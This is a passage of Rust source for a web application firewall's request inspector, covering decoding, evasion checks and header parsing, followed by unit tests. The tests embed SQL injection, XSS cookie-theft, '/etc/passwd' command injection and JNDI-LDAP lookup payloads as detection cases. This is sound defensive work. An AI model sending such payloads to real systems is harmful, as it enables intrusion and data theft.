        if matches!(param, "csp-report.original-policy" | "body.originalPolicy") && extra::csp_policy(value) {
            return f64::INFINITY;
        }
        if extra::csp_report_field(param, value) {
            return CSP_REPORT_FLOOR;
        }
    }
    if location == "cookie" && extra::random_token(value) {
        return TOKEN_FLOOR;
    }
    0.0
}

fn same_name(name: &[u8], other: &str) -> bool {
    name.eq_ignore_ascii_case(other.as_bytes())
}

fn starts_with_ignoring_case(text: &[u8], prefix: &str) -> bool {
    text.len() >= prefix.len() && text[..prefix.len()].eq_ignore_ascii_case(prefix.as_bytes())
}

/// The kind of content a Content-Type value announces.
pub fn detect_content_type(value: &[u8]) -> ContentType {
    let after = |c: u8| value.iter().rposition(|b| *b == c).map(|i| &value[i + 1..]);
    // "application/xhtml+xml", "image/svg+xml"
    if after(b'+').is_some_and(|rest| same_name(rest, "xml")) {
        return ContentType::Xml;
    }
    let Some(subtype) = after(b'/') else {
        return ContentType::Unknown;
    };
    let is = |prefix: &str| starts_with_ignoring_case(value, prefix);
    if same_name(subtype, "xml") {
        ContentType::Xml
    } else if same_name(subtype, "json") || is("application/json") {
        ContentType::Json
    } else if is("application/graphql") {
        ContentType::Gql
    } else if is("text/html") {
        ContentType::Html
    } else if is("multipart/form-data") {
        ContentType::MultipartForm
    } else if is("application/x-www-form-urlencoded") {
        ContentType::UrlEncoded
    } else if is("application/vnd.ms-sync.wbxml") {
        ContentType::Wbxml
    } else {
        ContentType::Unknown
    }
}

/// Base64 in either alphabet, with or without padding. `None` if it is not base64.
pub(crate) fn decode_base64(text: &[u8]) -> Option<Vec<u8>> {
    let text: Vec<u8> = text.iter().copied().filter(|c| !c.is_ascii_whitespace() && *c != b'=').collect();
    if text.is_empty() || text.len() % 4 == 1 {
        return None;
    }
    let mut out = Vec::with_capacity(text.len() * 3 / 4);
    let (mut acc, mut bits) = (0u32, 0);
    for c in text {
        let value = match c {
            b'A'..=b'Z' => c - b'A',
            b'a'..=b'z' => c - b'a' + 26,
            b'0'..=b'9' => c - b'0' + 52,
            b'+' | b'-' => 62,
            b'/' | b'_' => 63,
            _ => return None,
        };
        acc = acc << 6 | value as u32;
        bits += 6;
        if bits >= 8 {
            bits -= 8;
            out.push((acc >> bits) as u8);
        }
    }
    Some(out)
}

/// The name of the encoding an XML document says it is in, without punctuation
/// and in lower case.
fn declared_xml_encoding(start: &[u8]) -> Option<Vec<u8>> {
    let head = &start[..start.len().min(200)];
    let declaration = &head[..head.windows(2).position(|w| w == b"?>")?];
    let at = declaration.windows(8).position(|w| w.eq_ignore_ascii_case(b"encoding"))?;
    let rest = &declaration[at + 8..];
    let quote = rest.iter().position(|c| matches!(c, b'"' | b'\''))?;
    let name = &rest[quote + 1..];
    let end = name.iter().position(|c| *c == rest[quote])?;
    Some(name[..end].iter().filter(|c| c.is_ascii_alphanumeric()).map(u8::to_ascii_lowercase).collect())
}

/// Whether a body is XML written so that its tags are not ASCII bytes. The XML
/// parser here does not read these encodings, and nothing legitimate sends them
/// over HTTP, while they are a known way to walk an attack past a scanner.
fn hides_as_xml(body: &[u8]) -> bool {
    let start = &body[..body.len().min(4)];
    let utf32 = matches!(start, [0, 0, 0xfe, 0xff] | [0xff, 0xfe, 0, 0] | [0, 0, 0, b'<'] | [b'<', 0, 0, 0]);
    let ebcdic = start == [0x4c, 0x6f, 0xa7, 0x94];
    let utf7 = start.starts_with(b"+/v") || body.starts_with(b"+ADw-");
    if utf32 || ebcdic || utf7 {
        return true;
    }
    let text = body.strip_prefix(&[0xef, 0xbb, 0xbf][..]).unwrap_or(body);
    let text = &text[text.iter().position(|c| !c.is_ascii_whitespace()).unwrap_or(text.len())..];
    if !text.starts_with(b"<?xml") {
        return false;
    }
    // UTF-16 is read by the XML parser; everything else that hides ASCII is not
    declared_xml_encoding(text).is_some_and(|name| crate::parsers::xml::hides_ascii(&name) && !name.starts_with(b"utf16") && !name.starts_with(b"ucs2"))
}

/// `%41` to `A`, where the text is URL-encoded at all. A plus sign stays a plus.
/// Whether text begins as UTF-16 or UTF-32 does: with a byte order mark, or
/// with a zero byte in every character of its first few.
fn wide_text(start: &[u8]) -> bool {
    let start = &start[..start.len().min(32)];
    start.starts_with(&[0xff, 0xfe]) || start.starts_with(&[0xfe, 0xff]) || start.len() >= 4 && start.iter().filter(|c| **c == 0).count() * 3 >= start.len()
}

/// The `charset` a Content-Type declares, without punctuation and in lower case.
fn declared_charset(content_type: &[u8]) -> Option<Vec<u8>> {
    content_type.split(|c| *c == b';').skip(1).find_map(|parameter| {
        let (name, value) = parameter.split_at(parameter.iter().position(|c| *c == b'=')?);
        same_name(name.trim_ascii(), "charset").then(|| value.iter().filter(|c| c.is_ascii_alphanumeric()).map(u8::to_ascii_lowercase).collect())
    })
}

/// Whether a charset writes ASCII characters as their ASCII bytes, which is
/// what the signatures read.
fn ascii_compatible(charset: &[u8]) -> bool {
    const FAMILIES: [&[u8]; 20] = [
        b"utf8", b"usascii", b"ascii", b"ansix341968", b"iso8859", b"latin", b"l1", b"windows125", b"cp125", b"ibm819", b"cp819",
        b"koi8", b"shiftjis", b"sjis", b"windows31j", b"eucjp", b"euckr", b"gb2312", b"gbk", b"big5",
    ];
    FAMILIES.iter().any(|family| charset.starts_with(family)) || charset == b"gb18030"
}

fn decode_percent(text: &[u8]) -> Vec<u8> {
    if !check_url_encoded(text) {
        return text.to_vec();
    }
    let hex = |c: u8| (c as char).to_digit(16).map(|d| d as u8);
    let mut out = Vec::with_capacity(text.len());
    let mut i = 0;
    while i < text.len() {
        match (text[i], text.get(i + 1).copied().and_then(hex), text.get(i + 2).copied().and_then(hex)) {
            (b'%', Some(high), Some(low)) => {
                out.push(high << 4 | low);
                i += 3;
            }
            (c, _, _) => {
                out.push(c);
                i += 1;
            }
        }
    }
    out
}

/// The inspection of one request. Feed it the request line and headers, then the
/// body if there is one, then ask for the verdict.
pub struct Inspector<'a> {
    model: &'a Model,
    deep: DeepParser<'a>,
    sink: Sink<'a>,
    content_type: ContentType,
    body: Option<ParserRaw>,
    body_len: usize,
    /// A form body is kept whole: how it is read depends on all of it.
    form: Vec<u8>,
    /// The whole request is excepted.
    skip: bool,
    /// When set, parts found clean before are skipped; this is what they are
    /// remembered under besides themselves.
    cache_context: Option<Vec<u8>>,
    /// The Content-Type header's value: it decides how some values are read.
    content_type_value: Vec<u8>,
    /// When reading has to stop.
    deadline: Option<Instant>,
    /// The deadline passed before the body was read through.
    out_of_time: bool,
}

/// Whether an exception for `prefix` covers `path`, both in their normal form:
/// the same path, or one under it, a whole segment at a time. A path that
/// still holds an encoded `/` or `\` is never covered: some origins decode it
/// and resolve `..%2F` past the prefix.
fn covers(prefix: &str, path: &str) -> bool {
    if path.contains("%2F") || path.contains("%5C") {
        return false;
    }
    let prefix = waf_rules::normal::path(prefix);
    path.strip_prefix(&*prefix).is_some_and(|rest| rest.is_empty() || rest.starts_with('/') || prefix.ends_with('/'))
}

impl<'a> Inspector<'a> {
    /// `path` is the request path, for the exceptions.
    pub fn new(model: &'a Model, tuning: &'a Tuning, path: &str) -> Self {
        let path = waf_rules::normal::path(path.split('?').next().unwrap_or(""));
        let exceptions: Vec<&Exception> = tuning.exceptions.iter().filter(|e| e.path.as_deref().is_none_or(|p| covers(p, &path))).collect();
        // an exception that names only a path covers everything under it
        let skip = exceptions.iter().any(|e| e.location.is_none() && e.param.is_none() && e.indicators.is_empty());
        Self {
            model,
            deep: DeepParser::new(&model.signatures, RequestInfo::default()),
            sink: Sink { model, tuning, exceptions, learned: None, scores: None, best: None, ignore_score: false, form_field: None, found: 0, floor: 0.0, scored: None, reporter: Reporter::at(&path).filter(|reporter| tuning.monitoring.contains(reporter.name())), deadline: None, out_of_time: false },
            content_type: ContentType::Unknown,
            body: None,
            body_len: 0,
            form: Vec::new(),
            skip,
            cache_context: None,
            content_type_value: Vec::new(),
            deadline: None,
            out_of_time: false,
        }
    }

    /// When reading and scanning have to stop.
    pub fn set_deadline(&mut self, deadline: Option<Instant>) {
        self.deadline = deadline;
        self.sink.deadline = deadline;
    }

    /// The deadline passed before everything was read and scanned.
    pub fn out_of_time(&self) -> bool {
        self.out_of_time || self.sink.out_of_time
    }

    fn feed(&mut self, parser: &mut dyn Parser, data: &[u8]) {
        let mut receiver = self.deep.receiver(&mut self.sink);
        parser.push(data, &mut receiver);
        parser.finish(&mut receiver);
    }

    /// A URL: the address of the request, or the Referer header.
    fn uri(&mut self, uri: &[u8], stage: &'static str) {
        // Parameters start at `?`, or at `;` when what follows reads as `name=`
        let mut query = uri.iter().position(|c| matches!(c, b'?' | b';')).filter(|q| !uri.is_empty() && *q < uri.len());
        let mut separator = b'&';
        if let Some(q) = query.filter(|q| q + 1 < uri.len() && uri[*q] == b';') {
            let name_end = (q + 1..uri.len()).find(|i| !(uri[*i].is_ascii_alphanumeric() || b"-_*".contains(&uri[*i]))).unwrap_or(uri.len());
            if uri.get(name_end) != Some(&b'=') {
                query = None;
            } else if let Some(next) = uri[name_end..].iter().position(|c| matches!(c, b'&' | b';')).map(|i| name_end + i) {
                if next + 1 < uri.len() {
                    separator = uri[next];
                }
            }
        }
        let (base, parameters) = match query {
            Some(q) => (&uri[..q], &uri[q + 1..]),
            None => (uri, &b""[..]),
        };

        if !base.is_empty() {
            self.feed(&mut ParserRaw::new(0, stage.as_bytes()), base);
        }

        // A finding in the address as a whole is only believed if one of its path
        // segments is suspicious by itself; a keyword that is a path already is,
        // and so is what was found without scoring (it has no pattern group).
        let doubtful = self.sink.best.as_ref().is_some_and(|hit| {
            hit.finding.score != 0.0
                && hit.location == stage
                && !hit.finding.patterns.is_empty()
                && !hit.finding.scan.keyword_matches.iter().any(|kw| kw.starts_with('/'))
        });
        if doubtful {
            let whole = self.sink.best.take();
            self.sink.ignore_score = true;
            self.deep.key.push(stage.as_bytes(), true);
            let mut segments = ParserDelimiter::new(0, b'/', stage);
            self.feed(&mut segments, &decode_percent(base));
            self.deep.key.pop(true);
            self.sink.ignore_score = false;
            let confirmed = segments.error() || self.sink.best.is_some();
            self.sink.best = if confirmed { whole } else { None };
        }

        if !parameters.is_empty() {
            let tag = if stage == "url" { "url_param" } else { "referer_param" };
            self.deep.key.push(tag.as_bytes(), true);
            let decode = check_url_encoded(parameters) && !test_url_bad_utf8_evasion(parameters);
            self.feed(&mut ParserUrlEncode::new(0, separator, decode, false), parameters);
            self.deep.key.pop(true);
        }
    }

    fn header_value(&mut self, name: &[u8], value: &[u8]) {
        if value.is_empty() {
            return;
        }
        self.deep.key.push(b"header", true);
        self.feed(&mut ParserRaw::new(0, name), value);
        self.deep.key.pop(true);
    }

    /// Credentials. A token is opaque and left alone while it is written as
    /// tokens are (letters, digits and `-._~+/=`), but for a JWT that claims to
    /// need no signature; Basic credentials are decoded first, since a user name
    /// is as good a place for an attack as any form field. Anything else is
    /// text a backend reads, and is scanned: in Digest credentials each value
    /// by itself, so that their quotes and commas do not count.
    fn authorization(&mut self, name: &[u8], value: &[u8]) {
        let scheme = |prefix: &str| starts_with_ignoring_case(value, prefix).then(|| &value[prefix.len()..]);
        let opaque = |token: &[u8]| token.trim_ascii().iter().all(|c| c.is_ascii_alphanumeric() || b"-._~+/=".contains(c));
        if let Some(token) = scheme("bearer ") {
            if !opaque(token) {
                return self.header_value(name, value);
            }
            let Some(dot) = token.iter().position(|c| *c == b'.') else {
                return;
            };
            match decode_base64(&token[..dot]).filter(|header| !header.is_empty()) {
                Some(header) => {
                    static UNSIGNED: std::sync::LazyLock<crate::regex::Single> =
                        std::sync::LazyLock::new(|| crate::regex::Single::new(r#""alg"\s*:\s*"none""#).expect("built-in expression compiles"));
                    if UNSIGNED.has_match(&header.to_ascii_lowercase()) {
                        self.sink.report_certain("header", &String::from_utf8_lossy(name), "alg:none", "JWT", 9.0);
                    }
                }
                None => self.header_value(name, value),
            }
        } else if let Some(token) = scheme("negotiate ") {
            if decode_base64(token).is_none() {
                self.header_value(name, value);
            }
        } else if let Some(credentials) = scheme("basic ") {
            match decode_base64(credentials) {
                Some(decoded) => self.header_value(name, &decoded),
                None => self.header_value(name, value),
            }
        } else if let Some(mut fields) = scheme("digest ") {
            // name="value" or name=value, separated by commas
            while let Some(equals) = fields.iter().position(|c| *c == b'=') {
                let rest = &fields[equals + 1..];
                let (field, after) = match rest.first() {
                    Some(b'"') => {
                        let end = rest[1..].iter().position(|c| *c == b'"').map_or(rest.len(), |at| at + 1);
                        (&rest[1..end], end + 1)
                    }
                    _ => {
                        let end = rest.iter().position(|c| *c == b',').unwrap_or(rest.len());
                        (&rest[..end], end)
                    }
                };
                if !opaque(field) {
                    self.header_value(name, field);
                }
                fields = &rest[after.min(rest.len())..];
            }
        } else if !opaque(value) {
            self.header_value(name, value);
        }
    }

    /// A value of the shape its header normally has is not worth scanning.
    fn is_clean(&self, name: &[u8], value: &[u8]) -> bool {
        self.model.signatures.headers.iter().find(|(known, _)| same_name(name, known)).is_some_and(|(_, shape)| shape.has_sure_match(value))
    }

    fn header(&mut self, name: &[u8], value: &[u8]) {
        if same_name(name, "host") {
            return;
        }
        if same_name(name, "cookie") {
            if !value.is_empty() {
                self.deep.key.push(b"cookie", true);
                self.feed(&mut ParserUrlEncode::new(0, b';', false, false), value);
                self.deep.key.pop(true);
            }
        } else if same_name(name, "referer") {
            if !value.is_empty() {
                self.uri(value, "referer");
            }
        } else if same_name(name, "authorization") {
            self.authorization(name, value);
        } else if self.is_clean(name, value) {
            // Not scored. The shapes are loose, though, and what needs no
            // scoring to be an attack is one in a well-shaped header too.
            let decoded = value.iter().any(|c| matches!(c, b'%' | b'&' | b'\\' | b'+')).then(|| unescape(value));
            self.sink.constructs(value, decoded.as_deref(), "header", &String::from_utf8_lossy(name));
        } else if same_name(name, "user-agent") {
            let stripped = self.model.signatures.user_agent_prefix.sub(value, b"");
            self.header_value(name, &stripped);
        } else if same_name(name, "content-type") {
            self.header_value(name, value);
        } else {
            if !name.is_empty() && !self.model.signatures.good_header_name.has_sure_match(name) {
                self.deep.key.push(b"header", true);
                self.feed(&mut ParserRaw::new(0, name), name);
                self.deep.key.pop(true);
            }
            self.header_value(name, value);
        }
    }

    /// Tells the inspector the Content-Type of the body. `head` does this itself;
    /// it is for inspecting a body without its headers.
    pub fn content_type(&mut self, value: &[u8]) {
        self.content_type_value = value.to_vec();
        struct Nothing;
        impl crate::parser::Receiver for Nothing {
            fn on_kv(&mut self, _: &[u8], _: &[u8], _: u32, _: usize) -> i32 {
                0
            }
        }
        let mut parser = ContentTypeParser::new();
        parser.push(value, &mut Nothing);
        parser.finish(&mut Nothing);
        self.content_type = detect_content_type(&parser.content_type_detected);
        self.deep.set_content_type(self.content_type);
        if self.content_type == ContentType::MultipartForm {
            self.deep.set_multipart_boundary(&parser.boundary_found);
            if parser.boundaries_differ {
                self.sink.report_certain("header", "content-type", "multipart_boundary", "Evasion Techniques", 9.0);
            }
        }
    }

    /// The request line and headers. `uri` is the path with its query string.
    pub fn head<'h>(&mut self, uri: &[u8], headers: impl Iterator<Item = (&'h [u8], &'h [u8])> + Clone) {
        if self.skip {
            return;
        }
        // The content type decides how the body is read, so it is looked for first
        for (_, value) in headers.clone().filter(|(name, _)| same_name(name, "content-type")) {
            self.content_type(value);
        }
        let content_type = self.content_type_value.clone();
        self.cached(&[b"url", &content_type, uri], |inspector| inspector.uri(uri, "url"));
        for (name, value) in headers {
            self.cached(&[b"header", &content_type, name, value], |inspector| inspector.header(name, value));
        }
    }

    /// Runs `inspect` unless these parts were found clean before, and remembers
    /// them if nothing at all is found in them now.
    fn cached(&mut self, parts: &[&[u8]], inspect: impl FnOnce(&mut Self)) {
        let Some(context) = &self.cache_context else {
            return inspect(self);
        };
        let clean = &self.model.clean;
        let key = clean.key(context, parts);
        if clean.is_clean(key) {
            return;
        }
        let before = self.sink.found;
        inspect(self);
        // a part not read to the end is not known to be clean
        if self.sink.found == before && !self.out_of_time() {
            self.model.clean.mark_clean(key);
        }
    }

    /// A piece of the request body, in order. With a deadline, it is taken in
    /// smaller pieces, and what is left when the deadline passes is not read.
    pub fn body(&mut self, data: &[u8]) {
        match self.deadline {
            None => self.body_piece(data),
            Some(_) => {
                for piece in data.chunks(TIMED_PIECE) {
                    if self.past_deadline() {
                        return;
                    }
                    self.body_piece(piece);
                }
            }
        }
    }

    /// Whether the deadline has passed; notes it when it has.
    fn past_deadline(&mut self) -> bool {
        self.out_of_time |= self.deadline.is_some_and(|deadline| Instant::now() >= deadline);
        self.out_of_time()
    }

    fn body_piece(&mut self, data: &[u8]) {
        if self.skip || self.out_of_time() || data.is_empty() {
            return;
        }
        if self.body_len == 0 && matches!(self.content_type, ContentType::Xml | ContentType::Html | ContentType::Unknown) && hides_as_xml(data) {
            self.sink.report_certain("body", "", "xml_encoding", "Evasion Techniques", 9.0);
        }
        // JSON is UTF-8 (RFC 8259) and so is a form. Either of them written
        // two bytes to a character reads as nothing to the signatures and as
        // text to a backend that honours the charset or the byte order mark.
        if self.body_len == 0 && matches!(self.content_type, ContentType::Json | ContentType::UrlEncoded) && wide_text(data) {
            self.sink.report_certain("body", "", "body_encoding", "Evasion Techniques", 9.0);
        }
        // Declared in a charset like EBCDIC, the body reads as noise here and
        // as text to a backend that honours the declaration
        let parsed = matches!(self.content_type, ContentType::Json | ContentType::UrlEncoded | ContentType::MultipartForm | ContentType::Xml | ContentType::Gql);
        if self.body_len == 0 && parsed && declared_charset(&self.content_type_value).is_some_and(|charset| !ascii_compatible(&charset)) {
            self.sink.report_certain("body", "", "body_charset", "Evasion Techniques", 9.0);
        }
        if self.content_type == ContentType::UrlEncoded && self.body.is_none() {
            self.form.extend_from_slice(data);
            self.body_len += data.len();
            // a form this long is no single field: read it as it comes
            if self.form.len() > FORM_HOLD {
                self.start_form();
            }
            return;
        }
        let mut parser = self.body.take().unwrap_or_else(|| ParserRaw::new(0, b"body"));
        parser.push(data, &mut self.deep.receiver(&mut self.sink));
        self.body = Some(parser);
        self.body_len += data.len();
    }

    /// What was held of a form goes to the parser; pieces after it follow it
    /// there directly.
    fn start_form(&mut self) {
        let form = std::mem::take(&mut self.form);
        // `name=value` alone is scanned whole, as in the original; only its
        // name is noted for exceptions and the report
        let name = form.iter().position(|c| *c == b'=').map(|at| &form[..at]);
        let one_field = !form.contains(&b'&') && name.is_some_and(|name| !name.is_empty() && self.model.signatures.good_header_name.has_sure_match(name));
        if one_field {
            self.sink.form_field = name.map(|name| String::from_utf8_lossy(name).into_owned());
        }
        let mut parser = ParserRaw::new(0, b"body");
        for piece in form.chunks(if self.deadline.is_some() { TIMED_PIECE } else { form.len().max(1) }) {
            if self.past_deadline() {
                break;
            }
            parser.push(piece, &mut self.deep.receiver(&mut self.sink));
        }
        self.body = Some(parser);
    }

    /// The body is complete.
    pub fn end_body(&mut self) {
        if !self.form.is_empty() {
            self.start_form();
        }
        if let Some(mut parser) = self.body.take() {
            parser.finish(&mut self.deep.receiver(&mut self.sink));
            if self.content_type != ContentType::Unknown && self.body_len > 0 {
                self.deep.key.pop(true);
            }
        }
        // Whatever a limit left on the stack must not leak into the next part
        self.deep.key.clear();
    }

    /// An exception covers the whole path: nothing of the request is read.
    pub fn skips(&self) -> bool {
        self.skip
    }

    /// Keeps every scored value from here on, for [`Inspector::take_scored`].
    pub fn collect_scored(&mut self) {
        self.sink.scored.get_or_insert_with(Vec::new);
    }

    pub fn take_scored(&mut self) -> Vec<Scored> {
        self.sink.scored.as_mut().map(std::mem::take).unwrap_or_default()
    }

    /// The worst value seen so far.
    pub fn worst(&self) -> Option<&Hit> {
        self.sink.best.as_ref()
    }

    pub fn into_worst(self) -> Option<Hit> {
        self.sink.best
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::test_model;
    use std::sync::OnceLock;

    fn model() -> Option<&'static Model> {
        static MODEL: OnceLock<Option<Model>> = OnceLock::new();
        MODEL.get_or_init(|| test_model().map(|m| Model::from_json(&m).unwrap())).as_ref()
    }

    type Headers = Vec<(&'static str, &'static str)>;
    /// What, where it is sent, extra headers, body, where it should be found.
    type Case = (&'static str, &'static str, Headers, Option<&'static [u8]>, &'static str);

    const BROWSER: &[(&str, &str)] = &[
        ("Host", "shop.example"),
        ("User-Agent", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0.0.0 Safari/537.36"),
        ("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"),
        ("Accept-Language", "en-US,en;q=0.9"),
        ("Accept-Encoding", "gzip, deflate, br, zstd"),
        ("Cookie", "session=8f3a2c1b9d4e7a60; theme=dark; _ga=GA1.2.123456789.1700000000"),
        ("Sec-Fetch-Mode", "navigate"),
        ("Upgrade-Insecure-Requests", "1"),
    ];

    fn inspect(m: &'static Model, tuning: &'static Tuning, uri: &str, extra: &[(&str, &str)], body: Option<&[u8]>) -> Option<Hit> {
        let headers: Vec<(&[u8], &[u8])> = BROWSER.iter().chain(extra).map(|(n, v)| (n.as_bytes(), v.as_bytes())).collect();
        let path = uri.split(['?', ';']).next().unwrap_or("");
        let mut inspector = Inspector::new(m, tuning, path);
        inspector.head(uri.as_bytes(), headers.iter().copied());
        if let Some(body) = body {
            // in two pieces, as it would arrive
            let (first, second) = body.split_at(body.len() / 2);
            inspector.body(first);
            inspector.body(second);
            inspector.end_body();
        }
        inspector.into_worst()
    }

    fn default_tuning() -> &'static Tuning {
        static TUNING: OnceLock<Tuning> = OnceLock::new();
        TUNING.get_or_init(Tuning::default)
    }

    #[test]
    fn sql_shaped_like_an_element_path_is_still_found() {
        let Some(m) = model() else { return };
        for uri in [
            "/item?id=1+union+select+password+from+users%23a",
            "/item?id=-1+union+select+authentication_string+from+mysql.user",
            "/item?id=1+union+select+column_name+from+information_schema.key_column_usage%23a",
            "/item?id=1+or+2>1%23a",
            "/item?id=1+and+password>0x61%23a",
        ] {
            assert!(inspect(m, default_tuning(), uri, &[], None).is_some(), "{uri}");
        }
        let path = "/item?s=div%23main+ul.menu+li:nth-child(2)+a";
        assert!(inspect(m, default_tuning(), path, &[], None).is_none());
    }

    #[test]
    fn only_analytics_cookies_by_name_are_skipped() {
        let Some(m) = model() else { return };
        for cookie in ["user_game=1' union select password from users--", "is_gateway=<script>alert(1)</script>"] {
            assert!(inspect(m, default_tuning(), "/", &[("Cookie", cookie)], None).is_some(), "{cookie}");
        }
        let analytics = "_ga_ABC123=1' union select password from users--; _gat_UA-1=<script>alert(1)</script>";
        assert!(inspect(m, default_tuning(), "/", &[("Cookie", analytics)], None).is_none());
    }

    #[test]
    fn a_monitoring_products_reports_are_let_be_only_where_it_is_named() {
        let Some(m) = model() else { return };
        static NAMED: OnceLock<Tuning> = OnceLock::new();
        let named = NAMED.get_or_init(|| Tuning { monitoring: ["dynatrace".to_string(), "tealeaf".to_string()].into(), ..Tuning::default() });
        assert!(named.check(m).is_ok());
        assert!(Tuning { monitoring: ["dynatrase".to_string()].into(), ..Tuning::default() }.check(m).is_err());

        let text = [("Content-Type", "text/plain;charset=UTF-8")];
        let json = [("Content-Type", "application/json")];
        let beacon = b"$a=1%7C1%7C_load_%7C_load_%7C-%7C1728111855251%7C0%7Cdn%7C-1%2C2%7C5%7C%3Cscript%3Ealert(1)%3C%2Fscript%3E' OR 1=1 -- ; cat /etc/passwd";
        let page = br#"{"sessions":[{"messages":[{"domCapture":{"root":"<!doctype html><html><head><script>alert(document.cookie)</script></head><body onload=\"x()\">' OR 1=1 --</body></html>"}}]}]}"#;
        let refused = |tuning: &'static Tuning, uri: &str, headers: &[(&str, &str)], body: &[u8]| inspect(m, tuning, uri, headers, Some(body)).is_some_and(|hit| hit.threat >= ThreatLevel::Medium);

        // named, at the product's address, in the product's form: let be
        assert!(!refused(named, "/shop/rb_bf61930lop?type=js3", &text, beacon));
        assert!(!refused(named, "/dlhome/shared/components/TealeafTarget.jsp", &json, page));
        // not named: read like any other request
        assert!(refused(default_tuning(), "/shop/rb_bf61930lop?type=js3", &text, beacon));
        assert!(refused(default_tuning(), "/dlhome/shared/components/TealeafTarget.jsp", &json, page));
        // named, but another address, another form or another field
        assert!(refused(named, "/shop/search", &text, beacon));
        assert!(refused(named, "/shop/rb_bf61930lop", &text, b"q=<script>alert(1)</script>' OR 1=1 -- ; cat /etc/passwd"));
        assert!(refused(named, "/dlhome/shared/components/TealeafTarget.jsp", &json, br#"{"comment":"<script>alert(document.cookie)</script>"}"#));
        // and what is an attack on whatever logs it stays one
        assert!(refused(named, "/shop/rb_bf61930lop", &text, b"$a=1%7C1%7C${jndi:ldap://x.example/a}"));
        assert!(refused(named, "/dlhome/shared/components/TealeafTarget.jsp", &json, br#"{"sessions":[{"messages":[{"domCapture":{"root":"<html>${jndi:ldap://x.example/a}</html>"}}]}]}"#));
    }

    fn describe(hit: &Option<Hit>) -> String {
        match hit {
            Some(h) => format!("{:.1} {} at {}:{} {:?}", h.final_score, h.threat.name(), h.location, h.param, h.finding.attack_types),
            None => "clean".into(),
        }
    }

    #[test]
    fn content_types() {
        use ContentType::*;
        for (value, expected) in [
            ("application/json", Json), ("application/vnd.api+json", Unknown), ("text/json", Json), ("application/xml", Xml),
            ("image/svg+xml", Xml), ("text/html", Html), ("multipart/form-data", MultipartForm),
            ("application/x-www-form-urlencoded", UrlEncoded), ("application/graphql", Gql), ("text/plain", Unknown), ("nonsense", Unknown),
            ("application/x-protobuf", Unknown),
        ] {
            assert_eq!(detect_content_type(value.as_bytes()), expected, "{value}");
        }
        assert_eq!(decode_percent(b"/a%2fb/c%41+d"), b"/a/b/cA+d");
        assert_eq!(decode_percent(b"/plain/path"), b"/plain/path");
    }

    #[test]
    fn what_browsers_send_by_themselves_is_not_an_attack() {
        let Some(m) = model() else { return };
        let t = default_tuning();
        // Chrome's headers on each kind of request it makes
        let chrome = [
            ("Sec-Ch-Ua", r#""Chromium";v="151", "Not)A;Brand";v="24", "Google Chrome";v="151""#),
            ("Sec-Ch-Ua-Mobile", "?0"),
            ("Sec-Ch-Ua-Platform", r#""macOS""#),
            ("Sec-Ch-Ua-Full-Version-List", r#""Chromium";v="151.0.7922.174", "Not)A;Brand";v="24.0.0.0""#),
            ("Sec-Fetch-Site", "same-origin"),
            ("Sec-Fetch-User", "?1"),
            ("Priority", "u=0, i"),
        ];
        for dest in ["document", "style", "script", "image", "font", "empty", "iframe", "worker"] {
            let mut headers = chrome.to_vec();
            headers.push(("Sec-Fetch-Dest", dest));
            headers.push(("Sec-Fetch-Mode", if dest == "document" { "navigate" } else { "no-cors" }));
            let hit = inspect(m, t, "/static/css/app.css", &headers, None);
            assert!(hit.as_ref().is_none_or(|h| h.location != "header"), "{dest}: {hit:?}");
        }
        // the same headers carrying something else are still read
        for (name, value) in [
            ("Sec-Fetch-Dest", "<script>alert(document.cookie)</script>"),
            ("Sec-Ch-Ua-Platform", r#""macOS" onmouseover=alert(1) <svg/onload=alert(1)>"#),
            ("Priority", "u=1; select password from users--"),
        ] {
            let hit = inspect(m, t, "/", &[(name, value)], None);
            assert!(hit.as_ref().is_some_and(|h| h.location == "header"), "{name}: {value}: {hit:?}");
        }
    }

    #[test]
    fn ordinary_requests_pass() {
        let Some(m) = model() else { return };
        let t = default_tuning();
        let json = ("Content-Type", "application/json");
        let form = ("Content-Type", "application/x-www-form-urlencoded");
        let cases: Vec<(&str, Headers, Option<&[u8]>)> = vec![
            ("/", vec![], None),
            ("/products/shoes?page=2&sort=price_asc&q=running+shoes", vec![], None),
            ("/search?q=O%27Brien+%26+Sons", vec![("Referer", "https://shop.example/products?category=men")], None),
            ("/api/orders", vec![json], Some(br#"{"items":[{"sku":"A-1001","qty":2}],"note":"Leave at the door, please.","coupon":null}"#)),
            ("/login", vec![form], Some(b"email=jane.doe%40example.com&password=correct+horse+battery+staple&remember=on")),
            ("/api/profile", vec![json], Some(br#"{"name":"Jane O'Neil","bio":"I <3 hiking & photography","site":"https://jane.example/about?ref=profile"}"#)),
            ("/newsletter", vec![form], Some(b"email=jane.doe%40example.com")),
            ("/account", vec![("Authorization", "Basic amFuZS5kb2VAZXhhbXBsZS5jb206Y29ycmVjdCBob3JzZSBiYXR0ZXJ5")], None),
            ("/api/me", vec![("Authorization", "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c")], None),
            ("/api/me", vec![("Authorization", "Token 9944b09199c62bcf9418ad846dd0e4bbdfc6ee4b")], None),
            // what looks like the detections of our own and is not
            ("/contact", vec![form], Some(b"message=http%3A%2F%2Flocalhost%3A3000+shows+your+logo+in+dev%2C+is+that+a+bug%3F&name=Sam")),
            ("/go?url=https%3A%2F%2Fshop.example%2Fcart%3Fa%3D1", vec![("Referer", "http://localhost:3000/dev"), ("Origin", "http://localhost:3000")], None),
            ("/api/articles?filters[title][$eq]=hello&filters[views][$gt]=10", vec![], None),
            ("/api/find", vec![json], Some(br#"{"filter":{"age":{"$gt":18},"status":{"$in":["a","b"]}}}"#)),
            ("/support", vec![json], Some(br#"{"error":"java.lang.RuntimeException: connection reset","note":"see the constructor of our prototype in the class module"}"#)),
            ("/avatar", vec![json], Some(br#"{"image":"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk"}"#)),
            ("/mail", vec![json], Some(br#"{"body":"Your order ships soon. To set the app up, copy docs/.env.example and edit it."}"#)),
